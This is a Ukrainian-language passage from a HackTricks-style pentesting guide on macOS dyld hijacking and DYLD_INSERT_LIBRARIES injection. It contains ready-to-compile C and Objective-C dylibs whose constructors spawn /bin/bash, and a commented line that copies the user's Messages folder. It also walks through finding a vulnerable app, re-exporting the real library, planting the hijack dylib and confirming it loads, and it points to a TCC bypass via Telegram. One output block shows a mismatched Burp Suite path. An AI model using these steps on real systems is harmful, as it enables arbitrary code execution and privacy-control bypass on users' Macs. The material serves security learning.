# <span class="translation-source-anchor" id="macos-dyld-hijacking--dyld_insert_libraries"></span>Захоплення Dyld у macOS і DYLD_INSERT_LIBRARIES

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="dyld_insert_libraries-basic-example"></span>Базовий приклад DYLD_INSERT_LIBRARIES

**Бібліотека для впровадження** , щоб виконати командну оболонку:

```c
// gcc -dynamiclib -o inject.dylib inject.c

#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
__attribute__((constructor))

void myconstructor(int argc, const char **argv)
{
    syslog(LOG_ERR, "[+] dylib injected in %s\n", argv[0]);
    printf("[+] dylib injected in %s\n", argv[0]);
    execv("/bin/bash", 0);
    //system("cp -r ~/Library/Messages/ /tmp/Messages/");
}
```

Бінарний файл для атаки:

```c
// gcc hello.c -o hello
#include <stdio.h>

int main()
{
    printf("Hello, World!\n");
    return 0;
}
```

Injection:

```bash
DYLD_INSERT_LIBRARIES=inject.dylib ./hello
```

## <span class="translation-source-anchor" id="dyld-hijacking-example"></span>Приклад захоплення Dyld

Цільовий вразливий бінарний файл — `/Applications/VulnDyld.app/Contents/Resources/lib/binary`.

{{#tabs}}
{{#tab name="entitlements"}}

<pre class="language-bash" data-overflow="wrap"><code class="lang-bash">codesign -dv --entitlements :- "/Applications/VulnDyld.app/Contents/Resources/lib/binary"
<strong>[...]com.apple.security.cs.disable-library-validation[...]
</strong></code></pre>

{{#endtab}}

{{#tab name="LC_RPATH"}}

```bash
# Check where are the @rpath locations
otool -l "/Applications/VulnDyld.app/Contents/Resources/lib/binary" | grep LC_RPATH -A 2
          cmd LC_RPATH
      cmdsize 32
         path @loader_path/. (offset 12)
--
          cmd LC_RPATH
      cmdsize 32
         path @loader_path/../lib2 (offset 12)
```

{{#endtab}}

{{#tab name="@rpath"}}

```bash
# Check libraries loaded using @rpath and the versions used
otool -l "/Applications/VulnDyld.app/Contents/Resources/lib/binary" | grep "@rpath" -A 3
         name @rpath/lib.dylib (offset 24)
   time stamp 2 Thu Jan  1 01:00:02 1970
      current version 1.0.0
compatibility version 1.0.0
# Check the versions
```

{{#endtab}}
{{#endtabs}}

З попередньої інформації ми знаємо, що він **не перевіряє підпис завантажених бібліотек** і **намагається завантажити бібліотеку з**:

- `/Applications/VulnDyld.app/Contents/Resources/lib/lib.dylib`
- `/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib`

Однак першої бібліотеки не існує:

```bash
pwd
/Applications/VulnDyld.app

find ./ -name lib.dylib
./Contents/Resources/lib2/lib.dylib
```

Отже, її можна перехопити! Створіть бібліотеку, яка **виконує довільний код і експортує ті самі функції** , що й справжня бібліотека, повторно експортувавши її. І не забудьте скомпілювати її з очікуваними версіями:

```objectivec:lib.m
#import <Foundation/Foundation.h>

__attribute__((constructor))
void custom(int argc, const char **argv) {
    NSLog(@"[+] dylib hijacked in %s", argv[0]);
}
```

Скомпілюйте її:

```bash
gcc -dynamiclib -current_version 1.0 -compatibility_version 1.0 -framework Foundation /tmp/lib.m -Wl,-reexport_library,"/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib" -o "/tmp/lib.dylib"
# Note the versions and the reexport
```

Шлях повторного експорту, створений у бібліотеці, є відносним до завантажувача. Замінимо його на абсолютний шлях до бібліотеки, яку потрібно експортувати:

```bash
#Check relative
otool -l /tmp/lib.dylib| grep REEXPORT -A 2
         cmd LC_REEXPORT_DYLIB
         cmdsize 48
         name @rpath/libjli.dylib (offset 24)

#Change the location of the library absolute to absolute path
install_name_tool -change @rpath/lib.dylib "/Applications/VulnDyld.app/Contents/Resources/lib2/lib.dylib" /tmp/lib.dylib

# Check again
otool -l /tmp/lib.dylib| grep REEXPORT -A 2
          cmd LC_REEXPORT_DYLIB
      cmdsize 128
         name /Applications/Burp Suite Professional.app/Contents/Resources/jre.bundle/Contents/Home/lib/libjli.dylib (offset 24)
```

Нарешті, просто скопіюйте її до **перехопленого розташування**:

```bash
cp lib.dylib "/Applications/VulnDyld.app/Contents/Resources/lib/lib.dylib"
```

І **запустіть** бінарний файл та перевірте, чи **завантажилася бібліотека**:

<pre class="language-context"><code class="lang-context">"/Applications/VulnDyld.app/Contents/Resources/lib/binary"
<strong>2023-05-15 15:20:36.677 binary[78809:21797902] [+] dylib hijacked in /Applications/VulnDyld.app/Contents/Resources/lib/binary
</strong>Usage: [...]
</code></pre>

> [!TIP]
> Чудовий опис того, як скористатися цією вразливістю, щоб обійти дозвіл Telegram на використання камери, можна знайти в [https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/) <sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="bigger-scale"></span>У більшому масштабі

Якщо ви плануєте спробувати впровадити бібліотеки в неочікувані бінарні файли, можна переглянути повідомлення про події, щоб з’ясувати, коли бібліотека завантажується в процес (у цьому випадку приберіть printf і запуск `/bin/bash`).

```bash
sudo log stream --style syslog --predicate 'eventMessage CONTAINS[c] "[+] dylib"'
```

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [CVE-2023-26818 — обхід TCC за допомогою Telegram у macOS](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)

{{#include ../../../../banners/hacktricks-training.md}}
